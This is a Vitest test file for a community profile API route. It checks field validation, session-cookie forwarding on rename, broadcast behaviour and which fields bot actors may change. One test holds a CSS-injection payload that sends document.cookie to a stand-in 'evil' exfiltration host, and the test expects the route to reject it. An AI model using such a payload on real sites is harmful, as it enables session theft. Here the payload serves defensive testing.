import { describe, it, expect, vi, beforeEach } from "vitest"
import { NextRequest } from "next/server"

const getProfile = vi.fn()
const getPublicProfileForViewer = vi.fn()
const updateProfile = vi.fn()
const updateBotProfileAboutMe = vi.fn()
const getBotBindingWithOwner = vi.fn()
const getUser = vi.fn()
const getUserPublic = vi.fn()
const listMemberServerIds = vi.fn()
const getMemberships = vi.fn()
const authApiUpdateUser = vi.fn()
const fanOutToServerMembers = vi.fn()
const fanOutStatusUpdate = vi.fn()
const fanOutProfileUpdate = vi.fn()
const pushBotEventToMachine = vi.fn()
let actorKind: "human" | "bot" = "human"

vi.mock("@/lib/db", () => ({ getDb: vi.fn(() => ({})), getPrimaryDb: vi.fn(() => ({})) }))

vi.mock("@/lib/auth", () => ({
  getAuth: vi.fn(() => ({
    api: { updateUser: (...a: unknown[]) => authApiUpdateUser(...a) },
  })),
}))

vi.mock("@/lib/community/server/fanout.server", () => ({
  fanOutStatusUpdate: (...a: unknown[]) => fanOutStatusUpdate(...a),
  fanOutProfileUpdate: (...a: unknown[]) => fanOutProfileUpdate(...a),
}))

vi.mock("@/lib/community/bots/bot-push", () => ({
  pushBotEventToMachine: (...a: unknown[]) => pushBotEventToMachine(...a),
}))

vi.mock("@alook/shared/db", async () => (await import("@/test/api-route-harness")).mockSharedQueries({
  communityUserProfile: {
    getProfile: (...a: unknown[]) => getProfile(...a),
    getPublicProfileForViewer: (...a: unknown[]) => getPublicProfileForViewer(...a),
    updateProfile: (...a: unknown[]) => updateProfile(...a),
    updateBotProfileAboutMe: (...a: unknown[]) => updateBotProfileAboutMe(...a),
  },
  communityBot: {
    getBotBindingWithOwner: (...a: unknown[]) => getBotBindingWithOwner(...a),
  },
  user: {
    getUserSelf: (...a: unknown[]) => getUser(...a),
    getUserPublic: (...a: unknown[]) => getUserPublic(...a),
  },
  communityMember: { listMemberServerIds: (...a: unknown[]) => listMemberServerIds(...a), getMemberships: (...a: unknown[]) => getMemberships(...a) },
}))

vi.mock("@/lib/middleware/community-actor", () => ({
  communityActorPolicy: () => ({ resolve: async (req: any) => {

    return ({ context: {
      env: {},
      actor: actorKind === "bot"
        ? { kind: "bot", userId: "b1", ownerUserId: "u1", machineId: "m1" }
        : { kind: "human", userId: "u1", email: "u@t.com" },

    } })
  } }),
}))

import { GET, PATCH } from "./route"

function patchReq(body: unknown) {
  return new NextRequest("http://localhost/api/community/users/me/profile", {
    method: "PATCH",
    body: JSON.stringify(body),
    headers: { "Content-Type": "application/json" },
  })
}

describe("GET /api/community/users/me/profile", () => {
  beforeEach(() => {
    vi.clearAllMocks()
    actorKind = "human"
    getUser.mockResolvedValue({
      id: "u1",
      name: "Jane Roe",
      discriminator: "4242",
      image: "/api/community/users/u1/avatar",
      avatarVersion: 0,
    })
  })

  it("returns defaults when no profile row exists", async () => {
    getProfile.mockResolvedValue(null)
    const res = await GET(new NextRequest("http://localhost/api/community/users/me/profile"), {} as never)
    expect(res.status).toBe(200)
    expect(await res.json()).toEqual({
      id: "u1",
      aboutMe: "",
      avatar: "/api/community/users/u1/avatar",
      avatarVersion: 0,
      bannerColor: null,
      discriminator: "4242",
      name: "Jane Roe",
      statusEmoji: null,
      statusText: null,
    })
  })

  it("returns the canonical user name and stored profile fields when they exist", async () => {
    getProfile.mockResolvedValue({ aboutMe: "hi", bannerColor: "#aabbcc", statusEmoji: "🎧", statusText: "Vibing" })
    const res = await GET(new NextRequest("http://localhost/api/community/users/me/profile"), {} as never)
    expect(await res.json()).toEqual({
      id: "u1",
      aboutMe: "hi",
      avatar: "/api/community/users/u1/avatar",
      avatarVersion: 0,
      bannerColor: "#aabbcc",
      discriminator: "4242",
      name: "Jane Roe",
      statusEmoji: "🎧",
      statusText: "Vibing",
    })
  })

  it("returns404 when the self user row is missing without inventing an identity", async () => {
    getProfile.mockResolvedValue(null)
    getUser.mockResolvedValue(null)
    const res = await GET(new NextRequest("http://localhost/api/community/users/me/profile"), {} as never)
    expect(res.status).toBe(404)
    expect(await res.json()).toEqual({ error: "profile not found" })
  })
})

describe("PATCH /api/community/users/me/profile", () => {
  beforeEach(() => {
    vi.clearAllMocks()
    actorKind = "human"
    authApiUpdateUser.mockResolvedValue({ headers: new Headers() })
    listMemberServerIds.mockResolvedValue([])
    getMemberships.mockResolvedValue([])
    fanOutStatusUpdate.mockResolvedValue(undefined)
    fanOutProfileUpdate.mockResolvedValue(undefined)
    pushBotEventToMachine.mockResolvedValue({ sent: 1 })
    getBotBindingWithOwner.mockResolvedValue({
      machineId: "m1",
      runtime: "codex-cli",
      ownerUserId: "u1",
      name: "Bot",
      discriminator: "4242",
      isActive: true,
    })
    getUserPublic.mockResolvedValue({ id: "u1", name: "Owner", discriminator: "9999" })
    updateProfile.mockImplementation(async (_db, _u, data) => ({
      aboutMe: data.aboutMe ?? null,
      bannerColor: data.bannerColor ?? null,
      statusEmoji: data.statusEmoji ?? null,
      statusText: data.statusText ?? null,
    }))
    updateBotProfileAboutMe.mockImplementation(async (_db, _u, aboutMe) => ({
      aboutMe,
      bannerColor: null,
      statusEmoji: null,
      statusText: "",
    }))
    getPublicProfileForViewer.mockImplementation(async (_db, id: string) => {
      const botAboutMe = updateBotProfileAboutMe.mock.calls.at(-1)?.[2]
      const data = updateProfile.mock.calls.at(-1)?.[2] ?? {}
      const rename = authApiUpdateUser.mock.calls.at(-1)?.[0]?.body?.name
      return {
        id,
        name: rename ?? (id === "b1" ? "Bot" : "Jane Roe"),
        discriminator: "4242",
        image: null,
        avatarVersion: 0,
        aboutMe: id === "b1" && botAboutMe !== undefined ? botAboutMe : (data.aboutMe ?? ""),
        bannerColor: data.bannerColor ?? null,
        statusEmoji: data.statusEmoji ?? null,
        statusText: data.statusText === undefined ? "" : data.statusText,
        identity: id === "b1"
          ? { kind: "bot", ownerProfile: { id: "u1" } }
          : { kind: "human" },
      }
    })
  })

  it("accepts a valid hex bannerColor", async () => {
    const res = await PATCH(patchReq({ bannerColor: "#aabbcc" }), {} as never)
    expect(res.status).toBe(200)
    expect(updateProfile).toHaveBeenCalledWith({}, "u1", { bannerColor: "#aabbcc" })
  })

  it("accepts a 3-digit hex bannerColor", async () => {
    const res = await PATCH(patchReq({ bannerColor: "#abc" }), {} as never)
    expect(res.status).toBe(200)
  })

  it("accepts null to clear the bannerColor", async () => {
    const res = await PATCH(patchReq({ bannerColor: null }), {} as never)
    expect(res.status).toBe(200)
    expect(updateProfile).toHaveBeenCalledWith({}, "u1", { bannerColor: null })
  })

  it("rejects CSS-injection payloads in bannerColor (400)", async () => {
    // The exact attack: smuggle a CSS expression that would execute in
    // a `style` attribute if the value isn't validated server-side.
    const res = await PATCH(
      patchReq({ bannerColor: "red; background: url('https://evil/exfil?c=' + document.cookie)" }),
      {} as never,
    )
    expect(res.status).toBe(400)
    expect(updateProfile).not.toHaveBeenCalled()
  })

  it("rejects named CSS colors (not in hex allowlist)", async () => {
    const res = await PATCH(patchReq({ bannerColor: "red" }), {} as never)
    expect(res.status).toBe(400)
  })

  it("rejects bannerColor without a leading #", async () => {
    const res = await PATCH(patchReq({ bannerColor: "aabbcc" }), {} as never)
    expect(res.status).toBe(400)
  })

  it("400 when name exceeds MAX_PROFILE_NAME_LENGTH", async () => {
    const res = await PATCH(patchReq({ name: "x".repeat(101) }), {} as never)
    expect(res.status).toBe(400)
    expect(authApiUpdateUser).not.toHaveBeenCalled()
  })

  it("400 when aboutMe exceeds MAX_PROFILE_ABOUT_LENGTH", async () => {
    const res = await PATCH(patchReq({ aboutMe: "x".repeat(1001) }), {} as never)
    expect(res.status).toBe(400)
    expect(updateProfile).not.toHaveBeenCalled()
  })

  it("400 when no fields are provided", async () => {
    const res = await PATCH(patchReq({}), {} as never)
    expect(res.status).toBe(400)
    expect(updateProfile).not.toHaveBeenCalled()
    expect(authApiUpdateUser).not.toHaveBeenCalled()
  })

  it("rename path goes through auth.api.updateUser (not a raw DB write) so the session cookie gets re-signed", async () => {
    const res = await PATCH(patchReq({ name: "New" }), {} as never)
    expect(res.status).toBe(200)
    expect(authApiUpdateUser).toHaveBeenCalledWith(
      expect.objectContaining({ body: { name: "New" }, returnHeaders: true }),
    )
  })

  it("rename broadcasts the canonical profile update", async () => {
    const res = await PATCH(patchReq({ name: "New" }), {} as never)
    expect(res.status).toBe(200)
    expect(fanOutProfileUpdate).toHaveBeenCalledWith(
      expect.objectContaining({ id: "u1", name: "New" }),
    )
  })

  it("status-only updates do not broadcast a profile frame", async () => {
    const res = await PATCH(patchReq({ statusText: "Busy" }), {} as never)
    expect(res.status).toBe(200)
    expect(fanOutProfileUpdate).not.toHaveBeenCalled()
  })

  it("forwards the Set-Cookie headers from auth.api.updateUser on the response", async () => {
    const headers = new Headers()
    headers.append("Set-Cookie", "better-auth.session_data=fresh; Path=/")
    authApiUpdateUser.mockResolvedValue({ headers })

    const res = await PATCH(patchReq({ name: "New" }), {} as never)
    expect(res.status).toBe(200)
    expect(res.headers.getSetCookie()).toContain("better-auth.session_data=fresh; Path=/")
  })

  it("a non-rename PATCH (aboutMe only) never calls auth.api.updateUser and forwards no rename cookies", async () => {
    const res = await PATCH(patchReq({ aboutMe: "hi" }), {} as never)
    expect(res.status).toBe(200)
    expect(authApiUpdateUser).not.toHaveBeenCalled()
    expect(res.headers.getSetCookie()).toEqual([])
  })

  it("returns shape consistent with GET (no userId leak)", async () => {
    getPublicProfileForViewer.mockResolvedValue({
      id: "u1",
      name: "Jane Roe",
      discriminator: "4242",
      image: null,
      avatarVersion: 0,
      aboutMe: "hi",
      bannerColor: "#aabbcc",
      statusEmoji: null,
      statusText: "",
      identity: { kind: "human" },
    })
    const res = await PATCH(patchReq({ aboutMe: "hi" }), {} as never)
    const body = await res.json()
    expect(body).toEqual({
      id: "u1",
      name: "Jane Roe",
      discriminator: "4242",
      avatar: null,
      avatarVersion: 0,
      aboutMe: "hi",
      bannerColor: "#aabbcc",
      statusEmoji: null,
      statusText: "",
    })
    expect(body).not.toHaveProperty("userId")
  })

  it("accepts a status-only PATCH (no aboutMe/bannerColor/name) — not rejected by the early-exit guard", async () => {
    const res = await PATCH(patchReq({ statusEmoji: "🎧" }), {} as never)
    expect(res.status).toBe(200)
    expect(updateProfile).toHaveBeenCalledWith({}, "u1", { statusEmoji: "🎧" })
  })

  it("accepts clearing statusEmoji/statusText to null/\"\"", async () => {
    const res = await PATCH(patchReq({ statusEmoji: null, statusText: null }), {} as never)
    expect(res.status).toBe(200)
    expect(updateProfile).toHaveBeenCalledWith({}, "u1", { statusEmoji: null, statusText: null })
  })

  it("rejects statusEmoji over MAX_EMOJI_BYTES (multi-codepoint ZWJ emoji near the boundary)", async () => {
    // Family emoji (man, woman, girl, boy joined by ZWJ) — well over 32 UTF-8
    // bytes as a single "emoji", unlike a long run of ASCII characters.
    const familyEmoji = "👨\u200d👩\u200d👧\u200d👦".repeat(2)
    const res = await PATCH(patchReq({ statusEmoji: familyEmoji }), {} as never)
    expect(res.status).toBe(400)
    expect(updateProfile).not.toHaveBeenCalled()
  })

  it("rejects statusText over MAX_STATUS_TEXT_LENGTH", async () => {
    const res = await PATCH(patchReq({ statusText: "x".repeat(61) }), {} as never)
    expect(res.status).toBe(400)
    expect(updateProfile).not.toHaveBeenCalled()
  })

  it("does not call fanOutStatusUpdate when only aboutMe changes", async () => {
    const res = await PATCH(patchReq({ aboutMe: "hi" }), {} as never)
    expect(res.status).toBe(200)
    expect(fanOutStatusUpdate).not.toHaveBeenCalled()
  })

  it("calls fanOutStatusUpdate when statusEmoji/statusText change", async () => {
    const res = await PATCH(patchReq({ statusEmoji: "🎧", statusText: "Vibing" }), {} as never)
    expect(res.status).toBe(200)
    expect(fanOutStatusUpdate).toHaveBeenCalledWith("u1", "🎧", "Vibing", null)
  })

  it("allows an active bot to update its own bio, mirrors instruction, fans out profile, and pushes bot:updated", async () => {
    actorKind = "bot"
    const res = await PATCH(patchReq({ aboutMe: "bot bio" }), {} as never)
    expect(res.status).toBe(200)
    expect(updateBotProfileAboutMe).toHaveBeenCalledWith({}, "b1", "bot bio")
    expect(updateProfile).not.toHaveBeenCalled()
    expect(authApiUpdateUser).not.toHaveBeenCalled()
    expect(fanOutStatusUpdate).not.toHaveBeenCalled()
    expect(fanOutProfileUpdate).toHaveBeenCalledWith(
      expect.objectContaining({ id: "b1", aboutMe: "bot bio" }),
    )
    expect(pushBotEventToMachine).toHaveBeenCalledWith(
      {},
      "m1",
      {
        type: "bot:updated",
        botId: "b1",
        name: "Bot",
        discriminator: "4242",
        description: "bot bio",
        ownerName: "Owner",
        ownerDiscriminator: "9999",
      },
    )
  })

  it("clears a bot's bio with description: undefined in bot:updated", async () => {
    actorKind = "bot"
    const res = await PATCH(patchReq({ aboutMe: "" }), {} as never)
    expect(res.status).toBe(200)
    expect(updateBotProfileAboutMe).toHaveBeenCalledWith({}, "b1", "")
    expect(pushBotEventToMachine).toHaveBeenCalledWith(
      {},
      "m1",
      expect.objectContaining({
        type: "bot:updated",
        botId: "b1",
        description: undefined,
      }),
    )
  })

  it("skips bot:updated push for an inactive bot while still mirroring bio and fanning out profile", async () => {
    actorKind = "bot"
    getBotBindingWithOwner.mockResolvedValue({
      machineId: "m1",
      runtime: "codex-cli",
      ownerUserId: "u1",
      name: "Bot",
      discriminator: "4242",
      isActive: false,
    })

    const res = await PATCH(patchReq({ aboutMe: "inactive bio" }), {} as never)

    expect(res.status).toBe(200)
    expect(updateBotProfileAboutMe).toHaveBeenCalledWith({}, "b1", "inactive bio")
    expect(fanOutProfileUpdate).toHaveBeenCalledWith(
      expect.objectContaining({ id: "b1", aboutMe: "inactive bio" }),
    )
    expect(getUserPublic).not.toHaveBeenCalled()
    expect(pushBotEventToMachine).not.toHaveBeenCalled()
  })

  it("returns 500 without writing when an active bot's owner cannot be resolved", async () => {
    actorKind = "bot"
    getUserPublic.mockResolvedValue(null)

    const res = await PATCH(patchReq({ aboutMe: "blocked bio" }), {} as never)

    expect(res.status).toBe(500)
    expect(updateBotProfileAboutMe).not.toHaveBeenCalled()
    expect(fanOutProfileUpdate).not.toHaveBeenCalled()
    expect(pushBotEventToMachine).not.toHaveBeenCalled()
  })

  it("human aboutMe patch uses updateProfile without touching bot mirror or machine push", async () => {
    actorKind = "human"
    const res = await PATCH(patchReq({ aboutMe: "human bio" }), {} as never)
    expect(res.status).toBe(200)
    expect(updateProfile).toHaveBeenCalledWith({}, "u1", { aboutMe: "human bio" })
    expect(updateBotProfileAboutMe).not.toHaveBeenCalled()
    expect(getBotBindingWithOwner).not.toHaveBeenCalled()
    expect(pushBotEventToMachine).not.toHaveBeenCalled()
  })

  it.each(["name", "bannerColor", "statusEmoji", "statusText"])(
    "returns 403 when a bot supplies forbidden field %s",
    async (field) => {
      actorKind = "bot"
      const res = await PATCH(patchReq({ [field]: "blocked" }), {} as never)
      expect(res.status).toBe(403)
      expect(updateProfile).not.toHaveBeenCalled()
      expect(updateBotProfileAboutMe).not.toHaveBeenCalled()
      expect(authApiUpdateUser).not.toHaveBeenCalled()
      expect(pushBotEventToMachine).not.toHaveBeenCalled()
    },
  )
})
